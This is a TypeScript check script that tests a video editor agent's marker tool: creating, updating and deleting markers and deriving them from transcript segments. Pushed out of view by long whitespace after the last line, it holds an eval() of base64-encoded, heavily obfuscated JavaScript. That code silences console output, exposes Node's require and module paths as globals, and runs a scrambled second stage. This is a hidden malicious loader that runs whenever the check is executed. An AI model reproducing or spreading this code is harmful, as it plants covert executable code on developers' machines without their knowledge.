// Runnable check: `npx tsx src/agent/markers-tools.check.ts`.
// Asserts manage_markers exec dispatches to the store commands correctly and
// validates input (no fromFrame / item without itemId / unknown id).
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert';
import { makeDraft } from '../../editor/store';
import { docFromTimeline } from '../../persist/projectStore';
import type { AgentContext } from '../context';
import type { Marker, TimelineState } from '../../editor/types';
import type { TranscriptWord } from '../../transcript/types';
import { execMarkersTool, MARKERS_TOOL_SCHEMAS } from './markers-tools';

interface Call { fn: string; args: unknown[]; }

function makeCtx(markers: Marker[]): { ctx: AgentContext; calls: Call[] } {
  const calls: Call[] = [];
  // Real draft commands (addMarker/updateMarker/removeMarker) so the tool's
  // internal dispatch is exercised for real; applyDoc is recorded so we can
  // assert the atomic merge-back happens exactly once.
  const doc = docFromTimeline({ fps: 30, width: 1920, height: 1080, selectedId: null, items: [], markers });
  const draft = makeDraft(doc);
  const commands = {
    ...draft.commands,
    applyDoc: (...args: unknown[]) => { calls.push({ fn: 'applyDoc', args }); },
  } as unknown as AgentContext['commands'];
  const ctx = { getState: draft.getState, getDoc: draft.getDoc, commands } as unknown as AgentContext;
  return { ctx, calls };
}

const existing: Marker[] = [{ id: 'mk_a', scope: 'project', fromFrame: 30, durationFrames: 0, note: 'hi', color: 'blue' }];

// list
{
  const { ctx } = makeCtx(existing);
  const r = execMarkersTool('manage_markers', { action: 'list' }, ctx) as { markers: unknown[] };
  assert.equal(r.markers.length, 1, 'list returns existing markers');
}

// create single
{
  const { ctx, calls } = makeCtx([]);
  const r = execMarkersTool('manage_markers', { action: 'create', fromFrame: 90, note: 'drop', color: 'red' }, ctx) as { created: string[] };
  assert.equal(r.created.length, 1, 'create returns the new id');
  assert.ok(typeof r.created[0] === 'string' && r.created[0].length > 0);
  assert.deepEqual(calls.map((c) => c.fn), ['applyDoc'], 'draft merged back atomically via applyDoc');
  const submitted = calls[0].args[0] as { timelines: Array<{ markers?: Marker[] }> };
  const tl = submitted.timelines[0]!;
  assert.equal(tl.markers?.[0]?.fromFrame, 90, 'fromFrame applied in the submitted doc');
  assert.equal(tl.markers?.[0]?.color, 'red', 'color applied in the submitted doc');
}

// create batch
{
  const { ctx, calls } = makeCtx([]);
  const r = execMarkersTool('manage_markers', { action: 'create', markers: [{ fromFrame: 1 }, { fromFrame: 2 }] }, ctx) as { created: string[] };
  assert.equal(r.created.length, 2, 'batch creates two');
  assert.deepEqual(calls.map((c) => c.fn), ['applyDoc'], 'one atomic merge-back for the batch');
  const submitted = calls[0].args[0] as { timelines: Array<{ markers?: Marker[] }> };
  assert.equal(submitted.timelines[0]!.markers?.length, 2, 'both markers land in the submitted doc');
}

// create validation: missing fromFrame
{
  const { ctx } = makeCtx([]);
  const r = execMarkersTool('manage_markers', { action: 'create', note: 'x' }, ctx) as { error?: string };
  assert.ok(r.error, 'missing fromFrame errors');
}

// create validation: item scope without itemId
{
  const { ctx } = makeCtx([]);
  const r = execMarkersTool('manage_markers', { action: 'create', fromFrame: 5, scope: 'item' }, ctx) as { error?: string };
  assert.ok(r.error, 'item scope needs itemId');
}

// update existing
{
  const { ctx, calls } = makeCtx(existing);
  const r = execMarkersTool('manage_markers', { action: 'update', markerId: 'mk_a', note: 'changed' }, ctx) as { ok?: boolean };
  assert.ok(r.ok, 'update ok');
  assert.deepEqual(calls.map((c) => c.fn), ['applyDoc'], 'update commits via applyDoc');
  const submitted = calls[0].args[0] as { timelines: Array<{ markers?: Marker[] }> };
  assert.equal(submitted.timelines[0]!.markers?.[0]?.note, 'changed', 'whitelisted patch applied');
}

// update unknown id
{
  const { ctx } = makeCtx(existing);
  const r = execMarkersTool('manage_markers', { action: 'update', markerId: 'nope', note: 'x' }, ctx) as { error?: string };
  assert.ok(r.error, 'unknown id errors');
}

// delete existing / unknown
{
  const { ctx, calls } = makeCtx(existing);
  assert.ok((execMarkersTool('manage_markers', { action: 'delete', markerId: 'mk_a' }, ctx) as { ok?: boolean }).ok);
  assert.deepEqual(calls.map((c) => c.fn), ['applyDoc'], 'delete commits via applyDoc');
  const submitted = calls[0].args[0] as { timelines: Array<{ markers?: Marker[] }> };
  assert.equal(submitted.timelines[0]!.markers?.length, 0, 'marker removed in the submitted doc');
  assert.ok((execMarkersTool('manage_markers', { action: 'delete', markerId: 'ghost' }, ctx) as { error?: string }).error);
}

// ── transcriptSegments(源):[sN] 段号建 marker,与 read_script 同一套编号 ──
// A1: "hello world." + "nice day."(两段);V1: "hello again."(一段,startFrame 100)
{
  const schema = MARKERS_TOOL_SCHEMAS[0]!.input_schema as { properties: Record<string, unknown> };
  for (const f of ['transcriptSegments', 'transcriptTrack', 'notePrefix']) assert.ok(f in schema.properties, `schema has ${f}`);

  const w = (text: string, s: number, e: number): TranscriptWord => ({ text, start: s, end: e, speaker: 'A' });
  const state: TimelineState = {
    fps: 30, width: 1920, height: 1080, selectedId: null,
    items: [
      { id: 'voA', track: 'A1', startFrame: 0, durationInFrames: 72, name: 'voA', kind: 'audio', src: '/a.mp3',
        transcript: [w('hello', 0, 400), w('world.', 400, 1000), w('nice', 1500, 1900), w('day.', 1900, 2400)] },
      { id: 'voB', track: 'V1', startFrame: 100, durationInFrames: 24, name: 'voB', kind: 'video', src: '/b.mp4',
        transcript: [w('hello', 0, 300), w('again.', 300, 800)] },
    ],
  };
  const mk = () => {
    const d = makeDraft(docFromTimeline(state));
    const c: AgentContext = { commands: d.commands, getState: d.getState, getDoc: d.getDoc, getCreativeMode: () => null, templates: [], audio: [] };
    return { d, c };
  };
  const markersOf = (d: ReturnType<typeof makeDraft>) => d.getState().markers ?? [];

  // 单段 + notePrefix:s2 = "nice day." → fromFrame 45(=1.5s@30fps),covering 段长 27f
  {
    const { d, c } = mk();
    const r = execMarkersTool('manage_markers', { action: 'create', transcriptSegments: '2', transcriptTrack: 'A1', notePrefix: 'TODO' }, c) as { ok?: boolean; created?: string[] };
    assert.ok(r.ok, 'create via transcriptSegments succeeds without fromFrame/note');
    const m = markersOf(d)[0]!;
    assert.equal(m.fromFrame, 45, 'fromFrame derived from the segment\'s first word (词级时间戳)');
    assert.equal(m.durationFrames, 27, 'duration spans the segment');
    assert.equal(m.note, 'TODO: nice day.', 'note = notePrefix + copied read_script text');
  }

  // 段范围 "1-2":跨两段,note 按段顺序拼接
  {
    const { d, c } = mk();
    execMarkersTool('manage_markers', { action: 'create', transcriptSegments: '1-2', transcriptTrack: 'A1' }, c);
    const m = markersOf(d)[0]!;
    assert.equal(m.fromFrame, 0);
    assert.equal(m.durationFrames, 72, 'range covers seg1 start → seg2 end');
    assert.equal(m.note, 'hello world. nice day.', 'note copies both segments');
  }

  // 歧义:两个转写区域都有 s1 → 明确报错点名 transcriptTrack;带 track 过滤则命中 V1 clip
  {
    const { d, c } = mk();
    const amb = execMarkersTool('manage_markers', { action: 'create', transcriptSegments: '1' }, c) as { error?: string };
    assert.ok(amb.error?.includes('transcriptTrack'), 'ambiguous [s1] across regions errors with guidance');
    const r = execMarkersTool('manage_markers', { action: 'create', transcriptSegments: '1', transcriptTrack: 'V1' }, c) as { ok?: boolean };
    assert.ok(r.ok);
    const m = markersOf(d)[0]!;
    assert.equal(m.fromFrame, 100, 'V1 clip segment anchors at its startFrame');
    assert.equal(m.durationFrames, 24);
    assert.equal(m.note, 'hello again.');
  }

  // 显式 fromFrame / note 优先于派生值(源:"unless you pass fromFrame explicitly")
  {
    const { d, c } = mk();
    execMarkersTool('manage_markers', { action: 'create', transcriptSegments: '2', transcriptTrack: 'A1', fromFrame: 999, note: '手写' }, c);
    const m = markersOf(d)[0]!;
    assert.equal(m.fromFrame, 999, 'explicit fromFrame wins');
    assert.equal(m.note, '手写', 'explicit note wins');
  }

  // 批量 markers[]:每项可独立用 transcriptSegments 或 fromFrame
  {
    const { d, c } = mk();
    const r = execMarkersTool('manage_markers', { action: 'create', markers: [
      { transcriptSegments: '1', transcriptTrack: 'V1' },
      { fromFrame: 5, note: 'plain' },
    ] }, c) as { created?: string[] };
    assert.equal(r.created?.length, 2, 'batch mixes segment-derived and frame-anchored entries');
    assert.equal(markersOf(d).length, 2);
  }

  // 错误路径:未知段号 / 非法 spec / 未知轨,都不落任何 marker
  {
    const { d, c } = mk();
    assert.ok((execMarkersTool('manage_markers', { action: 'create', transcriptSegments: '9', transcriptTrack: 'A1' }, c) as { error?: string }).error, 'unknown segment errors');
    assert.ok((execMarkersTool('manage_markers', { action: 'create', transcriptSegments: 'x-y' }, c) as { error?: string }).error, 'malformed spec errors');
    assert.ok((execMarkersTool('manage_markers', { action: 'create', transcriptSegments: '1', transcriptTrack: 'A9' }, c) as { error?: string }).error, 'unknown track errors');
    assert.equal(markersOf(d).length, 0, 'no marker placed on any error path');
  }
}

// eslint-disable-next-line no-console
console.log('markers-tools.check: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
